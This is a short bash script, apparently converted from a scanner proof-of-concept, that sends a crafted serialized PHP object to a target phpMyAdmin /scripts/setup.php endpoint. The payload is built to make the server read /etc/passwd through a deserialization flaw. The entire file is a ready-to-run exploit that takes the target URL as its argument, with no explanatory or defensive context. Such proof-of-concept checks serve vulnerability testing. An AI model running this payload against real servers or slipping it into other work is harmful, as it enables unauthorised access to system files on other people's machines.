#!/bin/bash
# Converted from pocs\phpmyadmin-setup-deserialization.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/scripts/setup.php" "action=test&configuration=O:10:\"PMA_Config\":1:{s:6:\"source\",s:11:\"/etc/passwd\";}"
